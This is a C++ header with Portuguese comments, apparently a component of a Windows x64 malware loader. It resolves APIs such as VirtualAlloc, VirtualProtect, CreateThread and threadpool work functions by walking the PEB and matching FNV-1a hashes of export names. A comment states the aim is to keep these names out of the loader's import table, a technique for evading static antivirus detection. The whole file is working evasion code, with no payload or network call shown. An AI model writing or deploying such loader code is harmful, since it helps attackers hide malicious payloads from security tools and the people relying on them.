// language: C++, file: api_hash.h, target: Windows x64
// Resolve APIs pelos exports dos modulos ja carregados (PEB) usando FNV-1a 64.
// Nenhum dos nomes abaixo (VirtualAlloc, VirtualProtect, GetProcAddress,
// LoadLibraryA...) aparece na IAT do loader: sao procurados em runtime.
#ifndef API_HASH_H
#define API_HASH_H

#include <windows.h>
#include <cstddef>
#include <cstdint>

namespace api_hash {

constexpr uint64_t H_VirtualAlloc       = 0xFA55E32C9D72A921ULL;
constexpr uint64_t H_VirtualProtect     = 0xED1006223ABBBD53ULL;
constexpr uint64_t H_VirtualFree        = 0xAE4C67FEDE0DB8B2ULL;
constexpr uint64_t H_GetProcAddress     = 0x578960F1FC7FFF25ULL;
constexpr uint64_t H_LoadLibraryA       = 0x69D265FE6B1C110FULL;
constexpr uint64_t H_LoadLibraryW       = 0x69D253FE6B1BF279ULL;
constexpr uint64_t H_GetModuleHandleW   = 0x0637416F7171EA26ULL;
constexpr uint64_t H_TpAllocWork        = 0xDEB582873727E32FULL;
constexpr uint64_t H_TpPostWork         = 0xF19EB9125BB1B706ULL;
constexpr uint64_t H_TpReleaseWork      = 0x73D6786645A5B66FULL;
constexpr uint64_t H_CreateThread       = 0xAC14EE106FF0F8B9ULL;
constexpr uint64_t H_RtlAddFunctionTable= 0x4E6BAA688EFFC928ULL;
constexpr uint64_t H_RtlRbInsertNodeEx  = 0x982940902A7CE389ULL;
constexpr uint64_t H_FlushInstructionCache = 0xD0FD5D243D0BCE6BULL;

inline uint64_t fnv1a(const char* s) {
    uint64_t h = 14695981039346656037ULL;
    while (*s) {
        h ^= static_cast<unsigned char>(*s++);
        h *= 1099511628211ULL;
    }
    return h;
}

struct UString {
    unsigned short Length;
    unsigned short MaximumLength;
    wchar_t* Buffer;
};

// Layout x64 de LDR_DATA_TABLE_ENTRY (InMemoryOrderLinks em 0x10).
struct LdrEntry {
    LIST_ENTRY in_load;
    LIST_ENTRY in_mem;
    LIST_ENTRY in_init;
    void* dll_base;
    void* entry_point;
    unsigned long size_of_image;
    UString full_name;
    UString base_name;
};

struct LdrData {
    unsigned long length;
    unsigned char initialized;
    void* ss_handle;
    LIST_ENTRY in_load;
    LIST_ENTRY in_mem;
    LIST_ENTRY in_init;
};

inline LdrData* ldr() {
    unsigned char* peb = reinterpret_cast<unsigned char*>(__readgsqword(0x60));
    if (!peb) return nullptr;
    return *reinterpret_cast<LdrData**>(peb + 0x18);
}

inline wchar_t lower_ascii(wchar_t c) {
    return (c >= L'A' && c <= L'Z') ? static_cast<wchar_t>(c + 32) : c;
}

inline bool ascii_equals_wide(const char* ascii, const wchar_t* wide, unsigned short wlen) {
    unsigned short n = 0;
    while (ascii[n]) ++n;
    if (n != wlen) return false;
    for (unsigned short i = 0; i < n; ++i) {
        char a = ascii[i];
        if (a >= 'A' && a <= 'Z') a = static_cast<char>(a + 32);
        if (a != static_cast<char>(lower_ascii(wide[i]))) return false;
    }
    return true;
}

inline void* find_loaded_module(const char* ascii_name) {
    LdrData* l = ldr();
    if (!l) return nullptr;
    for (LIST_ENTRY* p = l->in_mem.Flink; p != &l->in_mem; p = p->Flink) {
        LdrEntry* e = reinterpret_cast<LdrEntry*>(
            reinterpret_cast<unsigned char*>(p) - offsetof(LdrEntry, in_mem));
        if (e->base_name.Buffer &&
            ascii_equals_wide(ascii_name, e->base_name.Buffer, e->base_name.Length / 2)) {
            return e->dll_base;
        }
    }
    return nullptr;
}

inline void* export_lookup(void* base, uint64_t hash, int depth = 0) {
    if (!base || depth > 4) return nullptr;
    unsigned char* b = static_cast<unsigned char*>(base);
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(b);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0) return nullptr;
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(b + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return nullptr;
    const auto& dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dir.VirtualAddress || !dir.Size) return nullptr;
    auto* exp = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(b + dir.VirtualAddress);
    auto* names = reinterpret_cast<DWORD*>(b + exp->AddressOfNames);
    auto* funcs = reinterpret_cast<DWORD*>(b + exp->AddressOfFunctions);
    auto* ords = reinterpret_cast<WORD*>(b + exp->AddressOfNameOrdinals);
    for (DWORD i = 0; i < exp->NumberOfNames; ++i) {
        const char* name = reinterpret_cast<const char*>(b + names[i]);
        if (fnv1a(name) != hash) continue;
        const DWORD rva = funcs[ords[i]];
        if (rva >= dir.VirtualAddress && rva < dir.VirtualAddress + dir.Size) {
            // export encaminhado: "DLL.FUNC"
            const char* fwd = reinterpret_cast<const char*>(b + rva);
            char dll[64] = {};
            // ultimo ponto separa modulo e funcao
            const char* last = nullptr;
            for (const char* q = fwd; *q; ++q) if (*q == '.') last = q;
            if (!last) return nullptr;
            size_t dn = static_cast<size_t>(last - fwd);
            if (dn >= sizeof(dll)) dn = sizeof(dll) - 1;
            for (size_t k = 0; k < dn; ++k) dll[k] = fwd[k];
            dll[dn] = '\0';
            void* target = find_loaded_module(dll);
            if (!target) return nullptr;
            return export_lookup(target, fnv1a(last + 1), depth + 1);
        }
        return b + rva;
    }
    return nullptr;
}

inline void* resolve(uint64_t hash) {
    LdrData* l = ldr();
    if (!l) return nullptr;
    for (LIST_ENTRY* p = l->in_mem.Flink; p != &l->in_mem; p = p->Flink) {
        LdrEntry* e = reinterpret_cast<LdrEntry*>(
            reinterpret_cast<unsigned char*>(p) - offsetof(LdrEntry, in_mem));
        void* fn = export_lookup(e->dll_base, hash);
        if (fn) return fn;
    }
    return nullptr;
}

inline LPVOID va_alloc(LPVOID address, SIZE_T size, DWORD type, DWORD protect) {
    using fn_t = LPVOID(WINAPI*)(LPVOID, SIZE_T, DWORD, DWORD);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(resolve(H_VirtualAlloc));
    return fn ? fn(address, size, type, protect) : nullptr;
}

inline BOOL va_protect(LPVOID address, SIZE_T size, DWORD protect, DWORD* old) {
    using fn_t = BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, DWORD*);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(resolve(H_VirtualProtect));
    return fn ? fn(address, size, protect, old) : FALSE;
}

inline BOOL va_free(LPVOID address, SIZE_T size, DWORD type) {
    using fn_t = BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(resolve(H_VirtualFree));
    return fn ? fn(address, size, type) : FALSE;
}

inline FARPROC get_proc(HMODULE module, LPCSTR name) {
    using fn_t = FARPROC(WINAPI*)(HMODULE, LPCSTR);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(resolve(H_GetProcAddress));
    return fn ? fn(module, name) : nullptr;
}

inline HMODULE load_library_a(LPCSTR name) {
    using fn_t = HMODULE(WINAPI*)(LPCSTR);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(resolve(H_LoadLibraryA));
    return fn ? fn(name) : nullptr;
}

inline HMODULE load_library_w(LPCWSTR name) {
    using fn_t = HMODULE(WINAPI*)(LPCWSTR);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(resolve(H_LoadLibraryW));
    return fn ? fn(name) : nullptr;
}

inline HMODULE get_module_handle_w(LPCWSTR name) {
    using fn_t = HMODULE(WINAPI*)(LPCWSTR);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(resolve(H_GetModuleHandleW));
    return fn ? fn(name) : nullptr;
}

inline HANDLE create_thread(LPSECURITY_ATTRIBUTES sa, SIZE_T stack,
                            LPTHREAD_START_ROUTINE start, LPVOID param,
                            DWORD flags, LPDWORD tid) {
    using fn_t = HANDLE(WINAPI*)(LPSECURITY_ATTRIBUTES, SIZE_T,
                                 LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(resolve(H_CreateThread));
    return fn ? fn(sa, stack, start, param, flags, tid) : nullptr;
}

inline BOOL flush_instruction_cache(HANDLE process, PVOID base, SIZE_T size) {
    using fn_t = BOOL(WINAPI*)(HANDLE, PVOID, SIZE_T);
    static fn_t fn = nullptr;
    if (!fn) fn = reinterpret_cast<fn_t>(resolve(H_FlushInstructionCache));
    return fn ? fn(process, base, size) : FALSE;
}

}  // namespace api_hash

#endif  // API_HASH_H
